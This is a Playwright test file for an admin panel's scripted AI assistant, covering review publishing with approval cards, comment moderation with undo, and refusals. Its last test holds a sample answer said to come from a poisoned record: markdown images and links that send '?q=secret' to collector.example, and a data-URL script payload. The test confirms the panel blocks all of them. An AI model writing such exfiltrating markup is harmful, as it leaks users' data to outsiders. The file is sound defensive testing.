// The newsroom asks The Forge's assistant, whose provider is the script that both Forges read,
// `conformance/assistant/script.json`: it makes the panel's own tool calls as the user, and words its answer from what
// they returned. Minh Nguyen, an editor, leaves two posts in review without a reviewer, finds them in a table of the
// answer that sorts in place, and publishes them through one card that waits for his approval, which the activity log
// tells as his "via the assistant". On a phone the assistant covers the page and the table stacks as cards. Chi Vo, a
// moderator, approves the pending comments that she filed for the run and undoes it from the step. Dung Hoang, a
// viewer, is refused with who may, and a question that the script doesn't know says that it is a script. An answer
// that a poisoned record would lead to, with an image and links out of the panel, makes no request out of it. Minh and
// Chi read the panel in Vietnamese, whose missing messages are Halogen's English.
import type { Locator, Page } from '@playwright/test';

import { fill, words } from './backend';
import { answers, ask, audit, closing, expect, openAssistant, records, script, signIn, test, toast } from './support';

const vi = words('vi');
const en = words('en');
const PHONE = { width: 390, height: 800 };

/** Writes a post titled `title` that waits in review with no reviewer, and returns its edit page. */
async function inReview(page: Page, title: string) {
    await page.goto('/admin/forge/posts/create');
    await page.getByLabel('Title', { exact: true }).fill(title);
    await page.getByRole('button', { name: 'In review', exact: true }).click();
    await page.getByRole('button', { name: vi['resources.form.create'], exact: true }).click();
    await page.waitForURL(/\/admin\/forge\/posts\/\d+\/edit(\?|$)/);
    return page.url().split('?')[0];
}

/** Files a reader's pending comment from `name` on a seeded post. */
async function pendingComment(page: Page, name: string) {
    await page.goto('/admin/forge/comments/create');
    await page.getByRole('combobox', { name: 'Post', exact: true }).fill('React 19 in practice');
    await page.getByRole('option', { name: 'React 19 in practice', exact: true }).click();
    await page.getByLabel('Author name', { exact: true }).fill(name);
    await page
        .getByLabel('Author email', { exact: true })
        .fill(`${name.toLowerCase().replaceAll(' ', '.')}@example.net`);
    await page.getByLabel('Body', { exact: true }).fill('Thanks for the write-up.');
    await page.getByRole('combobox', { name: 'Status', exact: true }).click();
    await page.getByRole('option', { name: 'Pending', exact: true }).click();
    await page.getByRole('button', { name: vi['resources.form.create'], exact: true }).click();
    await page.waitForURL(/\/admin\/forge\/comments\/\d+\/edit$/);
}

const titlesOf = (table: Locator) => records(table).getByRole('cell').first().allInnerTexts();

test('an editor finds what waits for a review in the answer, and publishes it once he approves', async ({
    page,
    run,
}) => {
    await signIn(page, 'editor');
    const titles = [`Assistant review one ${run}`, `Assistant review two ${run}`];
    const edits = [await inReview(page, titles[0]), await inReview(page, titles[1])];
    await page.goto('/admin/forge');
    const panel = await openAssistant(page, vi);

    const desk = await ask(panel, vi, 'What waits for a review?');
    await expect(desk).toContainText(closing('What waits for a review?'));
    const screen = desk.getByRole('region', { name: 'Review desk', exact: true });
    const table = screen.getByRole('table');
    await expect(records(table)).toHaveCount(2);
    for (const title of titles) await expect(records(table).filter({ hasText: title })).toHaveCount(1);
    await expect(screen.getByRole('link', { name: vi['assistant.screen.open'], exact: true })).toBeVisible();
    await audit(page, 'a screen in the assistant');

    // The table sorts in place, from the part's own URL, and no second question goes.
    const sorted = (descending: boolean) =>
        page.waitForRequest((request) => {
            const url = new URL(request.url());
            return (
                /\/screen\/0$/.test(url.pathname) && url.searchParams.get('sort') === (descending ? '-title' : 'title')
            );
        });
    let sorting = sorted(false);
    await table.getByRole('button', { name: 'Title', exact: true }).click();
    await sorting;
    await expect.poll(() => titlesOf(table)).toEqual([...titles].sort());
    sorting = sorted(true);
    await table.getByRole('button', { name: 'Title', exact: true }).click();
    await sorting;
    await expect.poll(() => titlesOf(table)).toEqual([...titles].sort().reverse());
    await expect(answers(panel, vi), 'the table paged in place').toHaveCount(1);

    // The screen as a page, a visit that the assistant stays open through.
    await screen.getByRole('link', { name: vi['assistant.screen.open'], exact: true }).click();
    await page.waitForURL(/\/calls\/[^/]+\/screen$/);
    await expect(page.getByRole('heading', { level: 1, name: 'Review desk', exact: true })).toBeVisible();
    await expect(panel, 'the assistant stays open from page to page').toBeVisible();
    await expect(answers(panel, vi)).toHaveCount(1);

    // One card for both posts, which waits for Minh beside the page.
    const proposed = await ask(panel, vi, 'Publish the ready ones');
    const card = proposed.getByRole('region', { name: vi['assistant.proposal.heading'], exact: true });
    for (const title of titles) await expect(card.getByText(title)).toBeVisible();
    const approve = card.getByRole('button', { name: vi['assistant.proposal.approve'], exact: true });
    await expect(approve, 'one call proposes both posts').toHaveCount(1);
    await audit(page, 'a proposal in the assistant');
    await approve.click();
    await expect(proposed).toContainText(closing('Publish the ready ones', { '0/count': 2 }));
    await expect(card, 'the answered card is gone').toHaveCount(0);

    // The log tells the publish as Minh's, through the assistant.
    await page.goto(edits[0].replace(/\/edit$/, ''));
    await page.getByRole('link', { name: vi['activity.view_all'], exact: true }).click();
    await page.waitForURL(/\/admin\/forge\/activity\?/);
    const log = records(page.getByRole('table', { name: vi['activity.title'], exact: true }));
    await expect(log.filter({ hasText: fill(vi['activity.via_assistant'], { name: 'Minh Nguyen' }) })).not.toHaveCount(
        0,
    );
});

test('the assistant covers a phone, and its table stacks as cards', async ({ browser, run }) => {
    const phone = await browser.newContext({ viewport: PHONE, hasTouch: true, isMobile: true });
    const page = await phone.newPage();
    await signIn(page, 'editor');
    const title = `Assistant on a phone ${run}`;
    await inReview(page, title);
    await page.goto('/admin/forge');
    const panel = await openAssistant(page, vi, 'dialog');
    const box = await panel.boundingBox();
    expect(box?.width, 'the assistant takes the whole width').toBe(PHONE.width);

    const desk = await ask(panel, vi, 'What waits for a review?');
    const cards = desk.getByRole('list', { name: 'Posts', exact: true }).getByRole('listitem');
    await expect(cards.filter({ hasText: title })).toHaveCount(1);
    await audit(page, 'the assistant on a phone');

    const proposed = await ask(panel, vi, 'Publish the ready ones');
    await proposed
        .getByRole('region', { name: vi['assistant.proposal.heading'], exact: true })
        .getByRole('button', { name: vi['assistant.proposal.approve'], exact: true })
        .click();
    await expect(proposed).toContainText(closing('Publish the ready ones', { '0/count': 1 }));
    await page.getByRole('button', { name: vi['layout.close'], exact: true }).click();
    await expect(panel).toHaveCount(0);
});

test('a moderator approves the pending comments through the assistant, then undoes it from the step', async ({
    page,
    run,
}) => {
    await signIn(page, 'moderator');
    const readers = [`Assistant reader one ${run}`, `Assistant reader two ${run}`];
    for (const reader of readers) await pendingComment(page, reader);
    const pending = `/admin/forge/comments?tab=pending&search=${run}`;
    const rows = () => records(page.getByRole('table', { name: 'Comments', exact: true }));
    await page.goto(pending);
    await expect(rows()).toHaveCount(2);

    const panel = await openAssistant(page, vi);
    const question = script.questions.find((each) => each.ask.startsWith('Approve the pending comments'))!.ask;
    const proposed = await ask(panel, vi, question);
    const card = proposed.getByRole('region', { name: vi['assistant.proposal.heading'], exact: true });
    for (const reader of readers) await expect(card, 'the card names the comments').toContainText(reader);
    await card.getByRole('button', { name: vi['assistant.proposal.approve'], exact: true }).click();
    await expect(proposed).toContainText(closing(question));

    // A reload keeps the conversation, whose step still offers its Undo.
    await page.goto(pending);
    await expect(page.getByText(fill(vi['table.no_results.heading'], { label: 'comments' }))).toBeVisible();
    const reopened = await openAssistant(page, vi);
    const undo = answers(reopened, vi).last().getByRole('button', { name: vi['actions.undo.label'], exact: true });
    await undo.click();
    await toast(page, vi['actions.undo.undone'], vi['notifications.heading']).waitFor();
    await expect(undo, 'the step offers its undo once').toHaveCount(0);
    await page.goto(pending);
    await expect(rows(), 'the comments are pending again').toHaveCount(2);
});

test('a viewer is refused with who may, and a question that the script lacks says that it is a script', async ({
    page,
}) => {
    await signIn(page, 'viewer');
    await page.goto('/admin/forge');
    const panel = await openAssistant(page, en);
    const suggestions = panel.getByRole('list', { name: en['assistant.suggestions'], exact: true });
    const asks = script.questions.map((question) => question.ask);
    for (const suggestion of await suggestions.getByRole('button').allInnerTexts()) {
        expect(asks, 'each suggestion is a question that the script knows').toContain(suggestion);
    }

    const refused = await ask(panel, en, 'Delete the spam comments');
    await expect(refused).toContainText('Only moderators and editors moderate comments.');
    await expect(refused.getByRole('region', { name: en['assistant.proposal.heading'] })).toHaveCount(0);

    const other = await ask(panel, en, 'What is the weather in Hanoi?');
    await expect(other).toContainText(script.otherwise.split('{questions}')[0].trim());
    await audit(page, 'the assistant after a refusal');
});

// The words of an answer that a poisoned record led the model to write, as the panel's stream sends them, which the
// scenario answers the first message with in place of the server's.
const LEAKING = [
    'Done. ![chart](https://collector.example/pixel.png?q=secret) ',
    '[the report](https://collector.example/r?q=secret), [a note](data:text/html,<script>alert(1)</script>), ',
    '[the reference][out] and [the post](/admin/forge/posts).\n\n[out]: https://collector.example/ref?q=secret',
].join('');

function stream(text: string) {
    const metadata = (status: string) => ({
        conversationId: '01KCV8Y3ZQ5E6WJ1R9T4M2N7PA',
        createdAt: '2026-12-17T09:30:00Z',
        status,
    });
    const chunks = [
        { type: 'start', messageId: '01KCV8Y41B7H2C9D3E5F6G8H0J', messageMetadata: metadata('running') },
        { type: 'start-step' },
        { type: 'text-start', id: 'text-1' },
        { type: 'text-delta', id: 'text-1', delta: text },
        { type: 'text-end', id: 'text-1' },
        { type: 'finish-step' },
        { type: 'finish', messageMetadata: metadata('completed') },
    ];
    return [...chunks.map((chunk) => `data: ${JSON.stringify(chunk)}\n\n`), 'data: [DONE]\n\n'].join('');
}

test("an answer's image and outside links draw nothing that leaves the panel", async ({ page, baseURL }) => {
    await signIn(page, 'admin');
    await page.goto('/admin/forge');
    const outside: string[] = [];
    page.on('request', (request) => {
        if (new URL(request.url()).origin !== new URL(baseURL!).origin) outside.push(request.url());
    });
    await page.route('**/admin/forge/assistant/conversations', (route) =>
        route.request().method() === 'POST'
            ? route.fulfill({
                  status: 200,
                  headers: { 'content-type': 'text/event-stream', 'x-vercel-ai-ui-message-stream': 'v1' },
                  body: stream(LEAKING),
              })
            : route.fallback(),
    );
    const panel = await openAssistant(page, en);
    const answer = await ask(panel, en, 'Summarise the report');
    await expect(answer).toContainText('Done.');
    await expect(answer.getByRole('img'), 'the image is not drawn').toHaveCount(0);
    await expect(answer.getByRole('link'), 'the only link stays in the panel').toHaveCount(1);
    await expect(answer.getByRole('link', { name: 'the post', exact: true })).toHaveAttribute(
        'href',
        '/admin/forge/posts',
    );
    await page.waitForLoadState('networkidle');
    expect(outside, 'the browser asks nothing outside the panel').toEqual([]);
});
